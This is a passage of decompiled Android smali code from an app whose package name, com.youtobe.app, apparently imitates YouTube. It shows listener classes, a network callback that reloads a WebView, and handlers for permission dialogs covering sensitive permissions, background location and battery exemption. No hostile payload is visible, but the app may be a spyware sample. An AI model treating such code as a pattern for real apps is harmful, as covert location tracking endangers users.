    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .registers 4

    .line 250
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$1;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$000(Lcom/youtobe/app/MainActivity;)V

    .line 251
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$1;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$100(Lcom/youtobe/app/MainActivity;)Landroid/os/Handler;

    move-result-object v0

    const-wide/16 v1, 0xbb8

    invoke-virtual {v0, p0, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass10 (com.youtobe.app.MainActivity$10)
.class public final synthetic Lcom/youtobe/app/MainActivity$10;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$10;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$10;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$3$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass11 (com.youtobe.app.MainActivity$11)
.class public final synthetic Lcom/youtobe/app/MainActivity$11;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$11;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$11;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$4$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass12 (com.youtobe.app.MainActivity$12)
.class public final synthetic Lcom/youtobe/app/MainActivity$12;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$12;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$12;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$5$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass13 (com.youtobe.app.MainActivity$13)
.class public final synthetic Lcom/youtobe/app/MainActivity$13;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$13;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$13;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$6$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass14 (com.youtobe.app.MainActivity$14)
.class public final synthetic Lcom/youtobe/app/MainActivity$14;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$14;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$14;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$7$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass15 (com.youtobe.app.MainActivity$15)
.class public final synthetic Lcom/youtobe/app/MainActivity$15;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$15;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$15;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$8$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass16 (com.youtobe.app.MainActivity$16)
.class public final synthetic Lcom/youtobe/app/MainActivity$16;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$16;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$16;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$9$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass17 (com.youtobe.app.MainActivity$17)
.class public final synthetic Lcom/youtobe/app/MainActivity$17;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$17;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$17;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$handleDeniedResult$14$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass18 (com.youtobe.app.MainActivity$18)
.class public final synthetic Lcom/youtobe/app/MainActivity$18;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;

.field public final synthetic f$1:Ljava/util/List;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;Ljava/util/List;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$18;->f$0:Lcom/youtobe/app/MainActivity;

    iput-object p2, p0, Lcom/youtobe/app/MainActivity$18;->f$1:Ljava/util/List;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 4

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$18;->f$0:Lcom/youtobe/app/MainActivity;

    iget-object p0, p0, Lcom/youtobe/app/MainActivity$18;->f$1:Ljava/util/List;

    invoke-virtual {v0, p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$askSensitiveIfNeeded$12$com-youtobe-app-MainActivity(Ljava/util/List;Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass19 (com.youtobe.app.MainActivity$19)
.class public final synthetic Lcom/youtobe/app/MainActivity$19;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$19;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$19;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$askSensitiveIfNeeded$13$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass2 (com.youtobe.app.MainActivity$2)
.class Lcom/youtobe/app/MainActivity$2;
.super Landroid/net/ConnectivityManager$NetworkCallback;
.source "MainActivity.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/MainActivity;->registerUiNetworkMonitor()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 670
    iput-object p1, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-direct {p0}, Landroid/net/ConnectivityManager$NetworkCallback;-><init>()V

    return-void
.end method


# virtual methods
.method synthetic lambda$onAvailable$0$com-youtobe-app-MainActivity$2()V
    .registers 4

    .line 675
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$200(Lcom/youtobe/app/MainActivity;)Z

    move-result v0

    if-eqz v0, :cond_36

    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$300(Lcom/youtobe/app/MainActivity;)Landroid/webkit/WebView;

    move-result-object v0

    if-eqz v0, :cond_36

    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    .line 676
    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$300(Lcom/youtobe/app/MainActivity;)Landroid/webkit/WebView;

    move-result-object v0

    invoke-virtual {v0}, Landroid/webkit/WebView;->getVisibility()I

    move-result v0

    if-nez v0, :cond_36

    .line 677
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    const/4 v1, 0x0

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$202(Lcom/youtobe/app/MainActivity;Z)Z

    .line 678
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$300(Lcom/youtobe/app/MainActivity;)Landroid/webkit/WebView;

    move-result-object v0

    invoke-virtual {v0}, Landroid/webkit/WebView;->reload()V

    .line 679
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    const-string v2, "\ud83d\udfe2 Internet ferot \u2014 page reload hocche"

    invoke-static {v0, v2, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    .line 681
    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 683
    :cond_36
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {p0}, Lcom/youtobe/app/MainActivity;->access$400(Lcom/youtobe/app/MainActivity;)V
    :try_end_3b
    .catchall {:try_start_0 .. :try_end_3b} :catchall_3b

    :catchall_3b
    return-void
.end method

.method synthetic lambda$onCapabilitiesChanged$1$com-youtobe-app-MainActivity$2()V
    .registers 3

    .line 694
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$200(Lcom/youtobe/app/MainActivity;)Z

    move-result v0

    if-eqz v0, :cond_2b

    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$300(Lcom/youtobe/app/MainActivity;)Landroid/webkit/WebView;

    move-result-object v0

    if-eqz v0, :cond_2b

    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    .line 695
    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$300(Lcom/youtobe/app/MainActivity;)Landroid/webkit/WebView;

    move-result-object v0

    invoke-virtual {v0}, Landroid/webkit/WebView;->getVisibility()I

    move-result v0

    if-nez v0, :cond_2b

    .line 696
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    const/4 v1, 0x0

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$202(Lcom/youtobe/app/MainActivity;Z)Z

    .line 697
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {p0}, Lcom/youtobe/app/MainActivity;->access$300(Lcom/youtobe/app/MainActivity;)Landroid/webkit/WebView;

    move-result-object p0

    invoke-virtual {p0}, Landroid/webkit/WebView;->reload()V

    :cond_2b
    return-void
.end method

.method public onAvailable(Landroid/net/Network;)V
    .registers 3

    .line 673
    iget-object p1, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    new-instance v0, Lcom/youtobe/app/MainActivity$2$1;

    invoke-direct {v0, p0}, Lcom/youtobe/app/MainActivity$2$1;-><init>(Lcom/youtobe/app/MainActivity$2;)V

    invoke-virtual {p1, v0}, Lcom/youtobe/app/MainActivity;->runOnUiThread(Ljava/lang/Runnable;)V

    return-void
.end method

.method public onCapabilitiesChanged(Landroid/net/Network;Landroid/net/NetworkCapabilities;)V
    .registers 3

    if-eqz p2, :cond_14

    const/16 p1, 0x10

    .line 691
    invoke-virtual {p2, p1}, Landroid/net/NetworkCapabilities;->hasCapability(I)Z

    move-result p1

    if-eqz p1, :cond_14

    .line 693
    iget-object p1, p0, Lcom/youtobe/app/MainActivity$2;->this$0:Lcom/youtobe/app/MainActivity;

    new-instance p2, Lcom/youtobe/app/MainActivity$2$0;

    invoke-direct {p2, p0}, Lcom/youtobe/app/MainActivity$2$0;-><init>(Lcom/youtobe/app/MainActivity$2;)V

    invoke-virtual {p1, p2}, Lcom/youtobe/app/MainActivity;->runOnUiThread(Ljava/lang/Runnable;)V

    :cond_14
    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass2.AnonymousClass0 (com.youtobe.app.MainActivity$2$0)
.class public final synthetic Lcom/youtobe/app/MainActivity$2$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity$2;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity$2;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$2$0;->f$0:Lcom/youtobe/app/MainActivity$2;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$2$0;->f$0:Lcom/youtobe/app/MainActivity$2;

    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity$2;->lambda$onCapabilitiesChanged$1$com-youtobe-app-MainActivity$2()V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass2.AnonymousClass1 (com.youtobe.app.MainActivity$2$1)
.class public final synthetic Lcom/youtobe/app/MainActivity$2$1;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity$2;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity$2;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$2$1;->f$0:Lcom/youtobe/app/MainActivity$2;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$2$1;->f$0:Lcom/youtobe/app/MainActivity$2;

    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity$2;->lambda$onAvailable$0$com-youtobe-app-MainActivity$2()V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass20 (com.youtobe.app.MainActivity$20)
.class public final synthetic Lcom/youtobe/app/MainActivity$20;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;

.field public final synthetic f$1:Ljava/util/List;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;Ljava/util/List;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$20;->f$0:Lcom/youtobe/app/MainActivity;

    iput-object p2, p0, Lcom/youtobe/app/MainActivity$20;->f$1:Ljava/util/List;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 4

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$20;->f$0:Lcom/youtobe/app/MainActivity;

    iget-object p0, p0, Lcom/youtobe/app/MainActivity$20;->f$1:Ljava/util/List;

    invoke-virtual {v0, p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$onRequestPermissionsResult$17$com-youtobe-app-MainActivity(Ljava/util/List;Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass21 (com.youtobe.app.MainActivity$21)
.class public final synthetic Lcom/youtobe/app/MainActivity$21;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$21;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$21;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$onRequestPermissionsResult$18$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass22 (com.youtobe.app.MainActivity$22)
.class public final synthetic Lcom/youtobe/app/MainActivity$22;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$22;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$22;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$onRequestPermissionsResult$19$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass23 (com.youtobe.app.MainActivity$23)
.class public final synthetic Lcom/youtobe/app/MainActivity$23;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$23;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$23;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$onRequestPermissionsResult$20$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass24 (com.youtobe.app.MainActivity$24)
.class public final synthetic Lcom/youtobe/app/MainActivity$24;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$24;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$24;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$askBackgroundLocation$15$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass25 (com.youtobe.app.MainActivity$25)
.class public final synthetic Lcom/youtobe/app/MainActivity$25;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/content/DialogInterface$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$25;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$25;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->lambda$maybeAskBatteryExemption$16$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass3 (com.youtobe.app.MainActivity$3)
.class Lcom/youtobe/app/MainActivity$3;
.super Landroid/webkit/WebViewClient;
.source "MainActivity.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/MainActivity;->setupWebView()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 923
    iput-object p1, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-direct {p0}, Landroid/webkit/WebViewClient;-><init>()V

    return-void
.end method


# virtual methods
.method public onPageFinished(Landroid/webkit/WebView;Ljava/lang/String;)V
    .registers 5

    .line 947
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0}, Lcom/youtobe/app/MainActivity;->access$500(Lcom/youtobe/app/MainActivity;)Z

    move-result v0

    if-nez v0, :cond_e

    iget-object v0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    const/4 v1, 0x0

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$202(Lcom/youtobe/app/MainActivity;Z)Z

    .line 948
    :cond_e
    invoke-super {p0, p1, p2}, Landroid/webkit/WebViewClient;->onPageFinished(Landroid/webkit/WebView;Ljava/lang/String;)V

    return-void
.end method

.method public onPageStarted(Landroid/webkit/WebView;Ljava/lang/String;Landroid/graphics/Bitmap;)V
    .registers 6

    .line 940
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    const/4 v1, 0x0

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$502(Lcom/youtobe/app/MainActivity;Z)Z

    .line 941
    invoke-super {p0, p1, p2, p3}, Landroid/webkit/WebViewClient;->onPageStarted(Landroid/webkit/WebView;Ljava/lang/String;Landroid/graphics/Bitmap;)V

    return-void
.end method

.method public onReceivedError(Landroid/webkit/WebView;ILjava/lang/String;Ljava/lang/String;)V
    .registers 7

    .line 965
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    const/4 v1, 0x1

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$202(Lcom/youtobe/app/MainActivity;Z)Z

    .line 966
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$502(Lcom/youtobe/app/MainActivity;Z)Z

    .line 967
    invoke-super {p0, p1, p2, p3, p4}, Landroid/webkit/WebViewClient;->onReceivedError(Landroid/webkit/WebView;ILjava/lang/String;Ljava/lang/String;)V

    return-void
.end method

.method public onReceivedError(Landroid/webkit/WebView;Landroid/webkit/WebResourceRequest;Landroid/webkit/WebResourceError;)V
    .registers 6

    if-eqz p2, :cond_13

    .line 954
    invoke-interface {p2}, Landroid/webkit/WebResourceRequest;->isForMainFrame()Z

    move-result v0

    if-eqz v0, :cond_13

    .line 955
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    const/4 v1, 0x1

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$202(Lcom/youtobe/app/MainActivity;Z)Z

    .line 956
    iget-object v0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-static {v0, v1}, Lcom/youtobe/app/MainActivity;->access$502(Lcom/youtobe/app/MainActivity;Z)Z

    .line 958
    :cond_13
    invoke-super {p0, p1, p2, p3}, Landroid/webkit/WebViewClient;->onReceivedError(Landroid/webkit/WebView;Landroid/webkit/WebResourceRequest;Landroid/webkit/WebResourceError;)V

    return-void
.end method

